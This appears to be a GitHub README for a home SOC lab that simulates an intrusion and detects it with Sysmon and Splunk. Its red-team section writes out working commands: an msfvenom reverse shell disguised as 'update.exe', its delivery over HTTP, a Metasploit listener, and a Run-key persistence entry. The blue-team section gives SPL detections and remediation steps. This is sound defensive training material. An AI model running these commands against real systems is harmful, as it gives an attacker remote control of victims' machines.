# 🛡️ End-to-End SOC Home Lab: Full Attack Lifecycle Simulation & Threat Detection with Splunk & Sysmon

![Lab Architecture](screenshots/01-lab-architecture.png)

## 📋 Executive Summary
This repository documents an end-to-end **Security Operations Center (SOC)** home lab engineered to simulate a multi-stage adversary intrusion and build high-fidelity defensive detections. By integrating **Sysmon** (System Monitor) telemetry with **Splunk Enterprise SIEM**, this project bridges the gap between offensive execution (**Red Team**) and defensive monitoring, threat hunting, and alert engineering (**Blue Team**).

Every phase of the simulated attack—from initial network discovery to reverse-shell Command & Control (C2) and registry-based persistence—is mapped to the **MITRE ATT&CK** framework and paired with custom **Splunk Processing Language (SPL)** detection rules and forensic artifacts.

---

## 🎯 Lab Objectives
* **Design & Isolate a Multi-OS SOC Environment:** Configure an isolated VirtualBox internal network (`intnet`) connecting an attacker node, a Windows endpoint, and a Linux SIEM server.
* **Configure Granular Endpoint Telemetry:** Deploy `Sysmon64` and the `Splunk Universal Forwarder` on Windows 10 to capture process creation (`EventCode 1`), network connections (`EventCode 3`), and registry modifications (`EventCode 13`).
* **Simulate a Realistic Cyber Kill Chain:** Execute network reconnaissance, generate a custom reverse-TCP payload, deliver it over HTTP, establish a C2 session, and configure user-level persistence.
* **Engineer Threat Hunting & Alerting Rules:** Write targeted SPL queries to uncover Indicators of Compromise (IoCs) and convert them into automated, scheduled alerts in Splunk Enterprise.

---

## 🏗️ Lab Architecture & Environment Specifications
All three virtual machines operate within a segmented host-only/internal network (`192.168.100.0/24`) managed via **Oracle VirtualBox** to prevent external traffic leakage while enabling full internal visibility.

| Role | Operating System | Hostname / User | IP Address | Installed Tools & Services |
| :--- | :--- | :--- | :--- | :--- |
| **Attacker Node** | Kali Linux (64-bit) | `kali` | `192.168.100.30` | `Nmap 7.991`, `msfvenom`, `Metasploit Framework`, `Python 3 HTTP Server` |
| **Victim Endpoint** | Windows 10 (Build 19045) | `DESKTOP-OTC250V` (`socuser`) | `192.168.100.20` | `Sysmon64`, `Splunk Universal Forwarder` |
| **SIEM Server** | Ubuntu Linux | `ubuntu26` | `192.168.100.10` | `Splunk Enterprise` (Receiving on `TCP/9997`, Web UI on `TCP/8000`, `index=sysmon`) |

![VirtualBox Lab Setup](screenshots/02-virtualbox-vms.png)

### Telemetry Ingestion Pipeline
1. **Endpoint Logging:** `Sysmon64` monitors system-level activity on `DESKTOP-OTC250V` and writes structured XML events to `Microsoft-Windows-Sysmon/Operational`.
2. **Log Forwarding:** The `Splunk Universal Forwarder` monitors the Sysmon operational channel (`inputs.conf`) and streams logs over `TCP/9997` (`outputs.conf`) to the Ubuntu SIEM server.
3. **SIEM Indexing:** Splunk Enterprise ingests, parses, and indexes the incoming Windows telemetry into a dedicated index (`index=sysmon`) for real-time search and correlation.

---

## ⚔️ Phase 1: Offensive Simulation (Red Team Execution)

### 1.1 Reconnaissance — Network Service Discovery (`T1046`)
From the Kali Linux attacker machine (`192.168.100.30`), a service and version scan was executed against the target Windows 10 host (`192.168.100.20`) using `Nmap` (`-sV` for service enumeration, `-Pn` to bypass ICMP ping blocks).

**Command Executed:**
```bash
nmap -sV -Pn 192.168.100.20
```

**Findings:**
* Host confirmed active (`0.00028s` latency).
* Exposed Windows services identified on TCP ports `135` (MSRPC), `139` (NetBIOS), `445` (SMB), `3389` (RDP / Terminal Services), and `5357` (WSDAPI HTTP).

![Nmap Reconnaissance](screenshots/03-nmap-recon.png)

---

### 1.2 Weaponization & Delivery — Ingress Tool Transfer (`T1105`)
A standalone 64-bit Windows reverse TCP shell executable (`update.exe`, `7.5 KB`) was crafted using `msfvenom`, configured to connect back to the attacker's IP (`192.168.100.30`) on port `4444`. To simulate social engineering or drive-by download delivery, the payload was staged on a lightweight Python HTTP server listening on port `80`.

**Commands Executed:**
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.100.30 LPORT=4444 -f exe -o update.exe
cd ~/Desktop/LAB && ls -lh update.exe && sudo python3 -m http.server 80
```

![Payload Delivery](screenshots/04-payload-delivery.png)

---

### 1.3 Exploitation & Command and Control (`T1059.003` & `T1571`)
A Metasploit `exploit/multi/handler` listener was initialized on `192.168.100.30:4444`. Once `update.exe` was downloaded and executed on the victim desktop (`C:\Users\socuser\Desktop\update.exe`), an interactive reverse command shell (`session 1`) was established.

**Command Executed:**
```bash
msfconsole -q -x "use exploit/multi/handler; set payload windows/x64/shell_reverse_tcp; set LHOST 192.168.100.30; set LPORT 4444; exploit"
```

**Post-Exploitation Verification:**
Running `whoami` and `ipconfig` inside the C2 shell confirmed full user-level command execution under `desktop-otc250v\socuser` on the `192.168.100.20` interface.

![Reverse Shell C2](screenshots/05-reverse-shell-c2.png)

---

### 1.4 Persistence — Registry Run Keys (`T1547.001`)
To maintain access across system reboots without requiring user re-execution, the native Windows `reg.exe` utility was invoked via the reverse shell to create a new string value (`SecurityUpdate`) inside the current user's `Run` key, pointing directly to the payload on the desktop.

**Command Executed:**
```cmd
reg add "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run" /v "SecurityUpdate" /t REG_SZ /d "C:\Users\socuser\Desktop\update.exe" /f
```

---

## 🔍 Phase 2: Threat Hunting & Detection Engineering (Blue Team)

### 2.1 Detecting Outbound C2 Network Traffic (`Sysmon EventCode 3`)
Standard perimeter monitoring often overlooks internal east-west traffic or non-standard outbound ports. By querying **Sysmon Event ID 3 (Network Connection)** in Splunk, analysts can correlate the exact binary responsible for initiating an external socket connection.

**Splunk Detection Query (SPL):**
```spl
index=sysmon EventCode=3 DestinationPort=4444
| table _time, Computer, User, Image, SourceIp, DestinationIp, DestinationPort
| sort - _time
```

**Forensic Analysis:**
* **Process (`Image`):** `C:\Users\socuser\Desktop\update.exe` (an unsigned binary executing from a user-writable Desktop directory).
* **Network Flow:** Outbound connection from `192.168.100.20` (`SourceIp`) to `192.168.100.30` (`DestinationIp`) over non-standard port `4444` (`DestinationPort`).

![Splunk C2 Network Detection](screenshots/06-splunk-c2-network.png)

---

### 2.2 Hunting Registry Run Key Persistence (`Sysmon EventCode 1 & 13`)
Adversaries frequently abuse `CurrentVersion\Run` keys for persistence. Combining **Sysmon Event ID 1 (Process Creation)** and **Sysmon Event ID 13 (RegistryEvent - Value Set)** provides complete visibility into both the command-line execution of `reg.exe` and the resulting registry modification.

**Splunk Threat Hunting Query (SPL):**
```spl
index=sysmon EventCode=1 (Image="*\\reg.exe" OR Image="*\\powershell.exe" OR Image="*\\cmd.exe") ("HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" OR "*\\CurrentVersion\\Run*")
| table _time, Computer, User, Image, CommandLine, ParentImage
| sort - _time
```

**Forensic Analysis:**
* **User Context:** `DESKTOP-OTC250V\socuser`
* **Binary Executed:** `C:\Windows\System32\reg.exe`
* **Captured CommandLine:** `reg add "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run" /v "SecurityUpdate" /t REG_SZ /d "C:\Users\socuser\Desktop\update.exe" /f`
* **Registry Artifact (`EventCode 13`):** Modification recorded under `HKU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\SecurityUpdate` with data pointing to `update.exe`.

![Splunk Persistence Detection](screenshots/07-splunk-persistence-detection.png)

---

### 2.3 Automated SIEM Alert Engineering
To transition from manual threat hunting to continuous proactive defense, the persistence detection query was saved as a scheduled **High-Severity Alert** in Splunk Enterprise.

* **Alert Title:** `Suspicious Registry Run Key Persistence`
* **Trigger Condition:** `Number of Results > 0`
* **Trigger Action:** `Add to Triggered Alerts` (Escalates immediately to the SOC analyst queue upon detection)

![Splunk Automated Alert](screenshots/08-splunk-alert.png)

---

## 🎯 MITRE ATT&CK Framework Mapping

| Kill Chain Phase | MITRE Tactic | Technique ID | Technique Name | Primary Detection Telemetry |
| :--- | :--- | :--- | :--- | :--- |
| **Reconnaissance** | Discovery | `T1046` | Network Service Discovery | Network IDS / Firewall Logs |
| **Delivery** | Command & Control | `T1105` | Ingress Tool Transfer | `Sysmon EventCode 1, 3, 11` |
| **Exploitation** | Execution | `T1059.003` | Windows Command Shell | `Sysmon EventCode 1` (`cmd.exe` lineage) |
| **Command & Control** | Command & Control | `T1571` | Non-Standard Port | `Sysmon EventCode 3` (`DestinationPort=4444`) |
| **Persistence** | Persistence | `T1547.001` | Registry Run Keys / Startup Folder | `Sysmon EventCode 1, 13` (`CurrentVersion\Run`) |

---

## 🛡️ Incident Response & Remediation Recommendations
If this activity were observed in a production enterprise environment, a SOC Tier 1/Tier 2 analyst should execute the following containment and hardening steps:

1. **Host Isolation:** Immediately isolate `DESKTOP-OTC250V` (`192.168.100.20`) via EDR/firewall rules to sever the active C2 channel to `192.168.100.30:4444`.
2. **Eradication:**
   * Terminate the malicious `update.exe` process and acquire a memory/disk sample for malware analysis.
   * Remove the unauthorized `SecurityUpdate` registry entry from `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`.
3. **Preventive Hardening:**
   * **Application Control:** Implement **AppLocker** or **Windows Defender Application Control (WDAC)** to block execution of unsigned binaries from user directories (`Desktop`, `Downloads`, `Temp`).
   * **Egress Filtering:** Enforce strict outbound firewall policies blocking non-standard high ports (`4444`) from workstation subnets.
   * **Privilege & Tool Restriction:** Audit and restrict access to LOLBins (`reg.exe`, `cmd.exe`, `powershell.exe`) for non-administrative user accounts.

---

## 📂 Repository Structure
```text
SOC-Home-Lab-Attack-Detection/
├── README.md
└── screenshots/
    ├── 01-lab-architecture.png
    ├── 02-virtualbox-vms.png
    ├── 03-nmap-recon.png
    ├── 04-payload-delivery.png
    ├── 05-reverse-shell-c2.png
    ├── 06-splunk-c2-network.png
    ├── 07-splunk-persistence-detection.png
    └── 08-splunk-alert.png
```
